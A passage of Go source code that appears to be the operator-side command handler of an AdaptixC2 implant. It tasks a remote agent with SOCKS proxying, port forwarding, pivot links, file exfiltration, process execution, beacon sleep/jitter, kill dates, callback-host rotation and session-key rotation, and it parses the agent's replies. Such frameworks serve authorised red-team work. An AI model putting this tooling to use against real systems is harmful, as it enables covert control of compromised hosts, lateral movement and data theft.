			hostArg, err = adaptix.GetStringArg(args, "address")
			if err != nil {
				goto RET
			}
			hostArg = strings.TrimSpace(hostArg)
			if hostArg == "" {
				err = errors.New("address must not be empty")
				goto RET
			}

			host := hostArg
			port := 0
			if ext.Transport == "OpenMalleableDNS" {
				if strings.Contains(hostArg, ":") {
					host, portStr, splitErr := net.SplitHostPort(hostArg)
					if splitErr != nil {
						err = fmt.Errorf("invalid address format, use hostname or host:port (e.g. www.example.com): %v", splitErr)
						goto RET
					}
					host = strings.TrimSpace(host)
					port, convErr := strconv.Atoi(portStr)
					if convErr != nil || port < 1 || port > 65535 {
						err = errors.New("port must be from 1 to 65535")
						goto RET
					}
				}
			} else {
				host, portStr, splitErr := net.SplitHostPort(hostArg)
				if splitErr != nil {
					err = fmt.Errorf("invalid address format, use host:port (e.g. www.example.com:1234): %v", splitErr)
					goto RET
				}
				host = strings.TrimSpace(host)
				port, convErr := strconv.Atoi(portStr)
				if convErr != nil || port < 1 || port > 65535 {
					err = errors.New("port must be from 1 to 65535")
					goto RET
				}
			}
			if host == "" {
				err = errors.New("host must not be empty")
				goto RET
			}

			index := int(0xFFFFFFFF)
			if indexRaw, ok := args["index"]; ok && indexRaw != nil {
				indexFloat, ok := indexRaw.(float64)
				if !ok {
					err = errors.New("index must be a positive integer")
					goto RET
				}
				index = int(indexFloat)
				if index < 1 || float64(index) != indexFloat {
					err = errors.New("index must be a positive integer")
					goto RET
				}
				index--
			}

			array = []interface{}{COMMAND_BC_HOSTS, 2, index, host, port}

		} else if subcommand == "remove" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 3, index - 1}

		} else if subcommand == "mode" {
			var modeFloat float64
			modeFloat, err = adaptix.GetFloatArg(args, "mode")
			if err != nil {
				goto RET
			}
			mode := int(modeFloat)
			if (mode != 1 && mode != 2 && mode != 3) || float64(mode) != modeFloat {
				err = errors.New("mode must be 1 (round_robin), 2 (fallback) or 3 (random)")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 4, mode - 1}

		} else if subcommand == "switch" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 5, index - 1}

		} else {
			err = errors.New("subcommand must be 'list', 'add', 'remove', 'mode' or 'switch'")
			goto RET
		}

	case "jobs":
		if subcommand == "list" {
			array = []interface{}{COMMAND_JOB_LIST}

		} else if subcommand == "kill" {
			var job string
			var jobId int64

			job, err = adaptix.GetStringArg(args, "task_id")
			if err != nil {
				goto RET
			}
			jobId, err = strconv.ParseInt(job, 16, 64)
			if err != nil {
				goto RET
			}

			array = []interface{}{COMMAND_JOBS_KILL, int(jobId)}
		} else {
			err = errors.New("subcommand must be 'list' or 'kill'")
			goto RET
		}

	case "link":
		if subcommand == "tcp" {
			var target string
			var port float64
			target, err = adaptix.GetStringArg(args, "target")
			if err != nil {
				goto RET
			}
			port, err = adaptix.GetFloatArg(args, "port")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_LINK, 2, target, int(port)}

		} else {
			err = errors.New("subcommand must be 'tcp'")
			goto RET
		}

	case "ls":
		var dir string
		dir, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_LS, dir}

	case "lportfwd":
		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		lportNumber, _ := adaptix.GetFloatArg(args, "lport")
		lport := int(lportNumber)
		if lport < 1 || lport > 65535 {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var lhost string
			var fhost string
			var tunnelId int64
			lhost, err = adaptix.GetStringArg(args, "lhost")
			if err != nil {
				goto RET
			}
			fhost, err = adaptix.GetStringArg(args, "fwdhost")
			if err != nil {
				goto RET
			}
			fportNumber, _ := adaptix.GetFloatArg(args, "fwdport")
			fport := int(fportNumber)
			if fport < 1 || fport > 65535 {
				err = errors.New("port must be from 1 to 65535")
				goto RET
			}

			tunnelId, err = Ts.TsTunnelCreateLportfwd(agentData.Id, "", lhost, lport, fhost, fport)
			if err != nil {
				goto RET
			}
			taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
			if err != nil {
				goto RET
			}

			taskData.Message = fmt.Sprintf("Started local port forwarding on %s:%d to %s:%d", lhost, lport, fhost, fport)
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopLportfwd(agentData.Id, lport)

			taskData.Message = fmt.Sprintf("Local port forwarding on %d stopped", lport)
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "mv":
		var src string
		var dst string
		src, err = adaptix.GetStringArg(args, "src")
		if err != nil {
			goto RET
		}
		dst, err = adaptix.GetStringArg(args, "dst")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_MV, src, dst}

	case "mkdir":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_MKDIR, path}

	case "profile":
		if subcommand == "download.chunksize" {
			var size float64
			size, err = adaptix.GetFloatArg(args, "size")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_PROFILE, 2, int(size)}

		} else if subcommand == "killdate" {
			var dt string
			dt, err = adaptix.GetStringArg(args, "datetime")
			if err != nil {
				goto RET
			}

			killDate := 0
			if dt != "0" {
				var t time.Time
				t, err = time.Parse("02.01.2006 15:04:05", dt)
				if err != nil {
					err = errors.New("Invalid date format, use: 'DD.MM.YYYY hh:mm:ss'")
					goto RET
				}
				killDate = int(t.Unix())
			}
			array = []interface{}{COMMAND_PROFILE, 3, killDate}

		} else if subcommand == "workingtime" {
			var t string
			t, err = adaptix.GetStringArg(args, "time")
			if err != nil {
				goto RET
			}

			workingTime := 0
			if t != "0" {
				workingTime, err = parseStringToWorkingTime(t)
				if err != nil {
					goto RET
				}
			}
			array = []interface{}{COMMAND_PROFILE, 4, workingTime}

		} else {
			err = errors.New("subcommand for 'profile' not found")
			goto RET
		}

	case "ps":
		if subcommand == "list" {
			err = errors.New("ps list is excluded from OpenMalleableAgentGo because process-table discovery is not platform-neutral in the Go standard library")
			goto RET

		} else if subcommand == "kill" {
			var pid float64
			pid, err = adaptix.GetFloatArg(args, "pid")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_PS_KILL, int(pid)}

		} else if subcommand == "run" {
			taskData.Type = adaptix.TASK_TYPE_JOB

			output := adaptix.GetBoolArg(args, "-o")
			programState := 0
			programArgs, _ := args["args"].(string)

			array = []interface{}{COMMAND_PS_RUN, output, false, programState, programArgs}

		} else {
			err = errors.New("subcommand must be 'list', 'kill' or 'run'")
			goto RET
		}

	case "pwd":
		array = []interface{}{COMMAND_PWD}

	case "rm":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_RM, path}

	case "rportfwd":
		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		lportNumber, _ := adaptix.GetFloatArg(args, "lport")
		lport := int(lportNumber)
		if lport < 1 || lport > 65535 {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var fhost string
			fhost, err = adaptix.GetStringArg(args, "fwdhost")
			if err != nil {
				goto RET
			}
			fportNumber, _ := adaptix.GetFloatArg(args, "fwdport")
			fport := int(fportNumber)
			if fport < 1 || fport > 65535 {
				err = errors.New("port must be from 1 to 65535")
				goto RET
			}

			var tunnelId int64
			tunnelId, err = Ts.TsTunnelCreateRportfwd(agentData.Id, "", lport, fhost, fport)
			if err != nil {
				goto RET
			}
			taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
			if err != nil {
				goto RET
			}

			messageData.Message = fmt.Sprintf("Starting reverse port forwarding %d to %s:%d", lport, fhost, fport)
			messageData.Status = adaptix.MESSAGE_INFO

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopRportfwd(agentData.Id, lport)

			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.Message = "Reverse port forwarding has been stopped"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "sleep":
		var sleepTime int
		var sleepInt int
		sleep, err := adaptix.GetStringArg(args, "sleep")
		if err != nil {
			goto RET
		}
		jitter, _ := adaptix.GetFloatArg(args, "jitter")
		jitterTime := int(jitter)

		sleepInt, err = strconv.Atoi(sleep)
		if err == nil {
			sleepTime = sleepInt
		} else {
			var t time.Duration
			t, err = time.ParseDuration(sleep)
			if err == nil {
				sleepTime = int(t.Seconds())
			} else {
				err = errors.New("sleep must be in '%h%m%s' format or number of seconds")
				goto RET
			}
		}
		if jitterTime < 0 || jitterTime > 100 {
			err = errors.New("jitter must be from 0 to 100")
			goto RET
		}
		if jitterTime > 0 {
			messageData.Message = fmt.Sprintf("Task: sleep to %v with %v%% jitter", sleep, jitterTime)
		} else {
			messageData.Message = fmt.Sprintf("Task: sleep to %v", sleep)
		}

		array = []interface{}{COMMAND_PROFILE, 1, sleepTime, jitterTime}

	case "burst":
		if subcommand == "show" {
			array = []interface{}{COMMAND_PROFILE, 6}
			messageData.Message = "Task: show burst config"

		} else if subcommand == "set" {
			var enabled float64
			var sleepVal float64
			var jitterVal float64
			enabled, err = adaptix.GetFloatArg(args, "enabled")
			if err != nil {
				err = errors.New("parameter 'enabled' must be set (1=on, 0=off)")
				goto RET
			}
			burstEnabled := int(enabled)
			if burstEnabled != 0 && burstEnabled != 1 {
				err = errors.New("parameter 'enabled' must be 0 or 1")
				goto RET
			}

			burstSleep := 50
			sleepVal, err = adaptix.GetFloatArg(args, "sleep")
			if err == nil {
				burstSleep = int(sleepVal)
				if burstSleep < 0 || burstSleep > 10000 {
					err = errors.New("burst sleep must be from 0 to 10000 ms")
					goto RET
				}
			}

			burstJitter := 0
			jitterVal, err = adaptix.GetFloatArg(args, "jitter")
			if err == nil {
				burstJitter = int(jitterVal)
				if burstJitter < 0 || burstJitter > 90 {
					err = errors.New("burst jitter must be from 0 to 90%%")
					goto RET
				}
			}

			messageData.Message = fmt.Sprintf("Task: set burst config - %s", formatBurstStatus(burstEnabled, burstSleep, burstJitter))
			array = []interface{}{COMMAND_PROFILE, 5, burstEnabled, burstSleep, burstJitter}

		} else {
			err = errors.New("subcommand for 'burst' must be 'show' or 'set'")
			goto RET
		}

	case "socks":
		var portNumber float64

		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		portNumber, err = adaptix.GetFloatArg(args, "port")
		port := int(portNumber)
		if port < 1 || port > 65535 || err != nil {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var address string
			var tunnelId int64
			address, err = adaptix.GetStringArg(args, "address")
			if err != nil {
				goto RET
			}

			version4 := adaptix.GetBoolArg(args, "-socks4")
			if version4 {
				tunnelId, err = Ts.TsTunnelCreateSocks4(agentData.Id, "", address, port)
				if err != nil {
					goto RET
				}
				taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
				if err != nil {
					goto RET
				}
				taskData.Message = fmt.Sprintf("Socks4 server running on port %d", port)

			} else {
				auth := adaptix.GetBoolArg(args, "-auth")
				if auth {
					var username string
					var password string
					username, err = adaptix.GetStringArg(args, "username")
					if err != nil {
						goto RET
					}
					password, err = adaptix.GetStringArg(args, "password")
					if err != nil {
						goto RET
					}
					tunnelId, err = Ts.TsTunnelCreateSocks5(agentData.Id, "", address, port, true, username, password)
					if err != nil {
						goto RET
					}
					taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
					if err != nil {
						goto RET
					}

					taskData.Message = fmt.Sprintf("Socks5 (with Auth) server running on port %d", port)

				} else {
					tunnelId, err = Ts.TsTunnelCreateSocks5(agentData.Id, "", address, port, false, "", "")
					if err != nil {
						goto RET
					}
					taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
					if err != nil {
						goto RET
					}

					taskData.Message = fmt.Sprintf("Socks5 server running on port %d", port)
				}
			}
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopSocks(agentData.Id, port)

			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.Message = "Socks5 server has been stopped"
			taskData.ClearText = "\n"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "terminate", "exit":
		if command == "exit" || subcommand == "" || subcommand == "process" {
			array = []interface{}{COMMAND_TERMINATE, 2}
		} else if subcommand == "thread" {
			array = []interface{}{COMMAND_TERMINATE, 1}
		} else {
			err = errors.New("subcommand must be 'thread' or 'process'")
			goto RET
		}

	case "unlink":
		var pivotName string
		pivotName, err = adaptix.GetStringArg(args, "id")
		if err != nil {
			goto RET
		}

		pivotId, _, _ := Ts.TsGetPivotInfoByName(pivotName)
		if pivotId == "" {
			err = fmt.Errorf("pivot %s does not exist", pivotName)
			goto RET
		}
		id, _ := strconv.ParseInt(pivotId, 16, 64)

		array = []interface{}{COMMAND_UNLINK, int(id)}

	case "upload":
		var fileName string
		var localFile string
		var fileContent []byte

		fileName, err = adaptix.GetStringArg(args, "remote_path")
		if err != nil {
			goto RET
		}
		localFile, err = adaptix.GetStringArg(args, "local_file")
		if err != nil {
			goto RET
		}
		fileContent, err = base64.StdEncoding.DecodeString(localFile)
		if err != nil {
			goto RET
		}

		memoryId := CreateTaskCommandSaveMemory(Ts, agentData.Id, fileContent)

		array = []interface{}{COMMAND_UPLOAD, memoryId, fileName}

	default:
		err = errors.New(fmt.Sprintf("Command '%v' not found", command))
		goto RET
	}

	taskData.Data, err = PackArray(array)

RET:
	return taskData, messageData, err
}

func (ext *ExtenderAgent) ProcessData(agentData adaptix.AgentData, decryptedData []byte) error {
	var outTasks []adaptix.TaskData

	taskData := adaptix.TaskData{
		Type:        adaptix.TASK_TYPE_TASK,
		AgentId:     agentData.Id,
		FinishDate:  time.Now().Unix(),
		MessageType: adaptix.MESSAGE_SUCCESS,
		Completed:   true,
		Sync:        true,
	}

	decompressed := decryptedData
	if ext.Transport == "OpenMalleableDNS" {
		var ok bool
		decompressed, ok = decompressZlibData(decryptedData)
		if !ok {
			return errors.New("invalid OpenMalleableDNS response frame")
		}
	} else if ext.Transport == "" {
		// Agents restored from versions that predate transport persistence may be DNS sessions.
		if legacyPayload, ok := decompressZlibData(decryptedData); ok {
			decompressed = legacyPayload
		}
	}

	packer := CreatePacker(decompressed)

	if false == packer.CheckPacker([]string{"int"}) {
		return errors.New("failed to unmarshal message")
	}

	size := packer.ParseInt32()
	if size-4 != packer.Size() {
		return errors.New("failed to unmarshal message")
	}

	for packer.Size() >= 8 {

		if false == packer.CheckPacker([]string{"int", "int"}) {
			goto HANDLER
		}

		TaskId := packer.ParseInt32()
		commandId := packer.ParseInt32()
		task := taskData
		task.TaskId = int64(TaskId)

		switch commandId {

		case COMMAND_CAT:
			if false == packer.CheckPacker([]string{"array", "array"}) {
				goto HANDLER
			}
			path := packer.ParseString()
			fileContent := packer.ParseBytes()
			task.Message = fmt.Sprintf("'%v' file content:", path)
			task.ClearText = string(fileContent)

		case COMMAND_CD:
			if false == packer.CheckPacker([]string{"array"}) {
				goto HANDLER
			}
			path := packer.ParseString()
			task.Message = "Current working directory:"
			task.ClearText = path

		case COMMAND_COPY:
			task.Message = "File copied successfully"

		case COMMAND_DOWNLOAD:
			if false == packer.CheckPacker([]string{"int", "byte"}) {
				goto HANDLER
			}
			fileId := int64(uint32(packer.ParseInt32()))
			downloadCommand := packer.ParseInt8()
			if downloadCommand == DOWNLOAD_START {
				if false == packer.CheckPacker([]string{"long", "array"}) {
					goto HANDLER
				}
				fileSize := packer.ParseInt64()
				fileName := packer.ParseString()
				task.Message = fmt.Sprintf("The download of the '%s' file (%v bytes) has started: [fid %d]", fileName, fileSize, fileId)
				task.Completed = false
				_ = Ts.TsDownloadAdd(agentData.Id, fileId, fileName, int64(fileSize))

			} else if downloadCommand == DOWNLOAD_CONTINUE {
				if false == packer.CheckPacker([]string{"array"}) {
					goto HANDLER
				}
				fileContent := packer.ParseBytes()
				task.Completed = false
				_ = Ts.TsDownloadUpdate(fileId, adaptix.TRANSFER_STATE_RUNNING, fileContent)
				continue

			} else if downloadCommand == DOWNLOAD_FINISH {
				task.Message = fmt.Sprintf("File download complete: [fid %d]", fileId)
				_ = Ts.TsDownloadClose(fileId, adaptix.TRANSFER_STATE_FINISHED)
			}

		case COMMAND_EXFIL:
			if false == packer.CheckPacker([]string{"int", "byte"}) {
				goto HANDLER
			}
			fileId := int64(uint32(packer.ParseInt32()))
			downloadState := packer.ParseInt8()

			if downloadState == adaptix.TRANSFER_STATE_STOPPED {
				task.Message = fmt.Sprintf("Download '%d' successful stopped", fileId)
				_ = Ts.TsDownloadUpdate(fileId, adaptix.TRANSFER_STATE_STOPPED, []byte(""))

			} else if downloadState == adaptix.TRANSFER_STATE_RUNNING {
				task.Message = fmt.Sprintf("Download '%d' successful resumed", fileId)
				_ = Ts.TsDownloadUpdate(fileId, adaptix.TRANSFER_STATE_RUNNING, []byte(""))

			} else if downloadState == adaptix.TRANSFER_STATE_CANCELED {
				task.Message = fmt.Sprintf("Download '%d' successful canceled", fileId)
				_ = Ts.TsDownloadClose(fileId, adaptix.TRANSFER_STATE_CANCELED)
			}

		case COMMAND_GETUID:
			if false == packer.CheckPacker([]string{"byte", "array", "array"}) {
				goto HANDLER
			}

			high := packer.ParseInt8()
			domain := packer.ParseString()
			username := packer.ParseString()
			message := ""

			if username != "" {
				if domain != "" {
					username = username + "@" + domain
				}
				message = fmt.Sprintf("You are '%v'", username)
				if high > 0 {
					message += " (root)"
				}
			}
			task.Message = message

		case COMMAND_HELLOWORLD:
			if false == packer.CheckPacker([]string{"array"}) {
				goto HANDLER
			}
			task.Message = "HelloWorld command completed"
			task.ClearText = packer.ParseString()

		case COMMAND_ROTATEKEY:
			if false == packer.CheckPacker([]string{"array"}) {
				goto HANDLER
			}
			newKey := packer.ParseBytes()
			if len(newKey) != 16 {
				task.MessageType = adaptix.MESSAGE_ERROR
				task.Message = "Failed to rotate AES session key"
				task.ClearText = "invalid rotatekey response\n"
				break
			}
			keyHex := hex.EncodeToString(newKey)
			keyCopy := make([]byte, len(newKey))
			copy(keyCopy, newKey)
			ext.stageSessionKey(agentData.Id, keyCopy)
			task.Message = "AES session key rotated"
			task.ClearText = fmt.Sprintf("New AES session key: %s\n", keyHex)

		case COMMAND_BC_HOSTS:
			if false == packer.CheckPacker([]string{"int", "byte", "array"}) {
				goto HANDLER
			}
			bcSubcommand := packer.ParseInt32()
			bcOk := packer.ParseInt8()
			bcText := Ts.TsConvertCpToUTF8(packer.ParseString(), agentData.ACP)
			task.ClearText = bcText
			if bcOk == 0 {
				task.MessageType = adaptix.MESSAGE_ERROR
				task.Message = "Hosts command failed"
				break
			}
			switch bcSubcommand {
			case 1:
				task.Message = "Callback hosts listed"
			case 2:
				task.Message = "Callback host added"
			case 3:
				task.Message = "Callback host removed"
			case 4:
				task.Message = "Callback host rotation mode changed"
			case 5:
				task.Message = "Callback host switched"
			default:
				task.Message = "Hosts command completed"
			}

		case COMMAND_JOB:
			if false == packer.CheckPacker([]string{"byte", "byte"}) {
				goto HANDLER
			}

			jobType := packer.ParseInt8()
			state := packer.ParseInt8()

			if jobType == JOB_TYPE_SHELL {
				tunnelId := task.TaskId

				if state == JOB_STATE_STARTING {
					Ts.TsTerminalConnResume(agentData.Id, tunnelId, false)

				} else if state == JOB_STATE_RUNNING {
					if false == packer.CheckPacker([]string{"array"}) {
						goto HANDLER
					}
					data := packer.ParseString()
					Ts.TsTerminalConnData(tunnelId, []byte(data))

				} else if state == JOB_STATE_KILLED {
					_ = Ts.TsTerminalConnClose(tunnelId, "Terminal stopped")

				} else if state == JOB_STATE_FINISHED {
					if false == packer.CheckPacker([]string{"int"}) {
						goto HANDLER
					}
					errorCode := packer.ParseInt32()
					status := fmt.Sprintf("Error [%d]: %s", errorCode, errnoString(errorCode))
					_ = Ts.TsTerminalConnClose(tunnelId, status)
				}

			} else {
				if state == JOB_STATE_RUNNING {
					if false == packer.CheckPacker([]string{"array"}) {
						goto HANDLER
					}
					task.Completed = false
					jobOutput := packer.ParseString()
					task.Message = fmt.Sprintf("Job [%v] output:", task.TaskId)
					task.ClearText = jobOutput
				} else if state == JOB_STATE_KILLED {
					task.Completed = true
					task.MessageType = adaptix.MESSAGE_INFO
					task.Message = fmt.Sprintf("Job [%v] canceled", task.TaskId)
				} else if state == JOB_STATE_FINISHED {
					task.Completed = true
					task.Message = fmt.Sprintf("Job [%v] finished", task.TaskId)
				}
			}

		case COMMAND_JOB_LIST:
			var Output string
			if false == packer.CheckPacker([]string{"int"}) {
				goto HANDLER
			}
			count := packer.ParseInt32()

			if count > 0 {
				Output += fmt.Sprintf(" %-10s  %-5s  %-13s\n", "JobID", "PID", "Type")
				Output += fmt.Sprintf(" %-10s  %-5s  %-13s", "--------", "-----", "-------")
				for i := 0; i < int(count); i++ {
					if false == packer.CheckPacker([]string{"int", "word", "word"}) {
						goto HANDLER
					}
					jobId := fmt.Sprintf("%08x", packer.ParseInt32())
					jobType := packer.ParseInt16()
					pid := packer.ParseInt16()

					stringType := "Unknown"
					if jobType == 0x1 {
						stringType = "Local"
					} else if jobType == 0x2 {
						stringType = "Remote"
					} else if jobType == 0x3 {
						stringType = "Process"
					} else if jobType == 0x4 {
						stringType = "Shell"
					}
					Output += fmt.Sprintf("\n %-10v  %-5v  %-13s", jobId, pid, stringType)
				}
				task.Message = "Job list:"
				task.ClearText = Output
			} else {
				task.Message = "No active jobs"
			}

		case COMMAND_JOBS_KILL:
			if false == packer.CheckPacker([]string{"byte", "int"}) {
				goto HANDLER
			}
			result := packer.ParseInt8()
			jobId := packer.ParseInt32()

			if result == 0 {
				task.MessageType = adaptix.MESSAGE_ERROR
				task.Message = fmt.Sprintf("Job %v not found", jobId)
			} else {
				task.Message = fmt.Sprintf("Job %v mark as Killed", jobId)
			}

		case COMMAND_LINK:
			if false == packer.CheckPacker([]string{"byte", "int", "array"}) {
				goto HANDLER
			}

			linkType := packer.ParseInt8()
			watermark := fmt.Sprintf("%08x", packer.ParseInt32())
			beat := packer.ParseBytes()

			childAgentId, _ := Ts.TsListenerInteralHandler(watermark, beat)
			_ = Ts.TsPivotCreate(fmt.Sprintf("%08x", task.TaskId), agentData.Id, childAgentId, "", false)

			if linkType == 2 {
				task.Message = fmt.Sprintf("----- New TCP pivot agent: [%v]===[%v] -----", agentData.Id, childAgentId)
				Ts.TsAgentConsoleOutput(childAgentId, "", adaptix.MESSAGE_SUCCESS, task.Message, "\n", true)
			}

		case COMMAND_LS:
			if false == packer.CheckPacker([]string{"byte"}) {
				goto HANDLER
			}
			result := packer.ParseInt8()

			var items []adaptix.ListingFileDataUnix
			var rootPath string

			if result == 0 {
				if false == packer.CheckPacker([]string{"int"}) {
					goto HANDLER
				}
				errorCode := packer.ParseInt32()
				task.Message = fmt.Sprintf("Error [%d]: %s", errorCode, errnoString(errorCode))
				task.MessageType = adaptix.MESSAGE_ERROR

			} else {
				if false == packer.CheckPacker([]string{"array", "int"}) {
					goto HANDLER
				}
				rootPath = packer.ParseString()

				filesCount := int(packer.ParseInt32())

				if filesCount == 0 {
					task.Message = fmt.Sprintf("The '%s' directory is EMPTY", rootPath)
				} else {

					var folders []adaptix.ListingFileDataUnix
					var files []adaptix.ListingFileDataUnix

					for i := 0; i < filesCount; i++ {
						hasFullEntry := packer.CheckPacker([]string{"byte", "long", "int", "int", "array", "array", "array"})
						hasLegacyEntry := packer.CheckPacker([]string{"byte", "long", "int", "array"})
						if !hasFullEntry && !hasLegacyEntry {
							goto HANDLER
						}
						isDir := packer.ParseInt8()
						fileData := adaptix.ListingFileDataUnix{
							IsDir: false,
							Size:  int64(packer.ParseInt64()),
						}
						var mtime uint
						if hasFullEntry {
							mode := packer.ParseInt32()
							mtime = packer.ParseInt32()
							fileData.Mode = unixModeString(mode)
							fileData.User = packer.ParseString()
							fileData.Group = packer.ParseString()
						} else {
							mtime = packer.ParseInt32()
							fileData.Mode = "----------"
						}
						fileData.Filename = packer.ParseString()

						t := time.Unix(int64(mtime), 0).UTC()
						fileData.Date = fmt.Sprintf("%02d/%02d/%d %02d:%02d", t.Day(), t.Month(), t.Year(), t.Hour(), t.Minute())

						if isDir > 0 {
							fileData.IsDir = true
							folders = append(folders, fileData)
						} else {
							files = append(files, fileData)
						}
					}

					items = append(folders, files...)

					OutputText := fmt.Sprintf(" %-11s %-10s %-10s %-14s %-20s  %s\n", "Mode", "User", "Group", "Size", "Last Modified      ", "Name")
					OutputText += fmt.Sprintf(" %-11s %-10s %-10s %-14s %-20s  %s", "----------", "--------", "--------", "---------", "----------------   ", "----")

					for _, item := range items {
						sizeStr := ""
						if !item.IsDir {
							sizeStr = SizeBytesToFormat(item.Size)
						}
						OutputText += fmt.Sprintf("\n %-11s %-10s %-10s %-14s %-20s  %-8v", item.Mode, item.User, item.Group, sizeStr, item.Date, item.Filename)
					}
					task.Message = fmt.Sprintf("Listing '%s'", rootPath)
					task.ClearText = OutputText
				}
			}
			Ts.TsClientGuiFilesUnix(task, rootPath, items)

		case COMMAND_MKDIR:
			if false == packer.CheckPacker([]string{"array"}) {
				goto HANDLER
			}
			path := packer.ParseString()
			task.Message = fmt.Sprintf("Directory '%v' created successfully", path)

		case COMMAND_MV:
			task.Message = "File moved successfully"

		case COMMAND_PIVOT_EXEC:
			if false == packer.CheckPacker([]string{"int", "array"}) {
				goto HANDLER
			}

			pivotId := fmt.Sprintf("%08x", packer.ParseInt32())
			pivotData := packer.ParseBytes()

			_, _, childAgentId := Ts.TsGetPivotInfoById(pivotId)

			_ = Ts.TsAgentProcessData(childAgentId, pivotData)

		case COMMAND_PROFILE:
			if false == packer.CheckPacker([]string{"int"}) {
				goto HANDLER
			}
			subcommand := packer.ParseInt32()

			if subcommand == 1 {
				if false == packer.CheckPacker([]string{"int", "int"}) {
					goto HANDLER
				}
				agentData.Sleep = packer.ParseInt32()
				agentData.Jitter = packer.ParseInt32()

				task.Message = "Sleep time has been changed"

				_ = Ts.TsAgentUpdateData(agentData)

			} else if subcommand == 2 {
				if false == packer.CheckPacker([]string{"int"}) {
					goto HANDLER
				}
				size := packer.ParseInt32()
				task.Message = fmt.Sprintf("Download chunk size set to %v bytes", size)

			} else if subcommand == 3 {
				if false == packer.CheckPacker([]string{"int"}) {
					goto HANDLER
				}
				agentData.KillDate = int(packer.ParseInt32())

				task.Message = "Option 'killdate' is set"
				if agentData.KillDate == 0 {
					task.Message = "The 'killdate' option is disabled"
				}

				_ = Ts.TsAgentUpdateData(agentData)

			} else if subcommand == 4 {
				if false == packer.CheckPacker([]string{"int"}) {
					goto HANDLER
				}
				agentData.WorkingTime = int(packer.ParseInt32())

				task.Message = "Option 'workingtime' is set"
				if agentData.WorkingTime == 0 {
					task.Message = "The 'workingtime' option is disabled"
				}

				_ = Ts.TsAgentUpdateData(agentData)

			} else if subcommand == 5 {
				if false == packer.CheckPacker([]string{"int", "int", "int"}) {
					goto HANDLER
				}
				burstEnabled := packer.ParseInt32()
				burstSleep := packer.ParseInt32()
				burstJitter := packer.ParseInt32()

				task.Message = fmt.Sprintf("Burst config updated: %s", formatBurstStatus(int(burstEnabled), int(burstSleep), int(burstJitter)))

			} else if subcommand == 6 {
				if false == packer.CheckPacker([]string{"int", "int", "int"}) {
					goto HANDLER
				}
				burstEnabled := packer.ParseInt32()
				burstSleep := packer.ParseInt32()
				burstJitter := packer.ParseInt32()

				task.Message = fmt.Sprintf("Burst config: %s", formatBurstStatus(int(burstEnabled), int(burstSleep), int(burstJitter)))
			}

		case COMMAND_PS_LIST:
			if false == packer.CheckPacker([]string{"byte", "int"}) {
				goto HANDLER
			}

			result := packer.ParseInt8()

			var proclist []adaptix.ListingProcessDataUnix

			if result == 0 {
				errorCode := packer.ParseInt32()
				task.Message = fmt.Sprintf("Error [%d]: %s", errorCode, errnoString(errorCode))
				task.MessageType = adaptix.MESSAGE_ERROR

			} else {
				processCount := int(packer.ParseInt32())

				if processCount == 0 {
					task.Message = "Failed to get process list"
					task.MessageType = adaptix.MESSAGE_ERROR
					break
				}

				contextMaxSize := 10

				for i := 0; i < processCount; i++ {
					if false == packer.CheckPacker([]string{"word", "word", "array", "byte", "array", "array"}) {
						goto HANDLER
					}
					procData := adaptix.ListingProcessDataUnix{
						Pid:  uint(packer.ParseInt16()),
						Ppid: uint(packer.ParseInt16()),
						TTY:  packer.ParseString(),
					}

					elevated := packer.ParseInt8()
					username := packer.ParseString()

					if username != "" {
						procData.Context = username
						if elevated > 0 {
							procData.Context += " *"
						}

						if len(procData.Context) > contextMaxSize {
							contextMaxSize = len(procData.Context)
						}
					}

					procData.ProcessName = packer.ParseString()
					proclist = append(proclist, procData)
				}

				type TreeProc struct {
					Data     adaptix.ListingProcessDataUnix
					Children []*TreeProc
				}

				procMap := make(map[uint]*TreeProc)
				var roots []*TreeProc

				for _, proc := range proclist {
					node := &TreeProc{Data: proc}
					procMap[proc.Pid] = node
				}

				for _, node := range procMap {
					if node.Data.Ppid == 0 || node.Data.Pid == node.Data.Ppid {
						roots = append(roots, node)
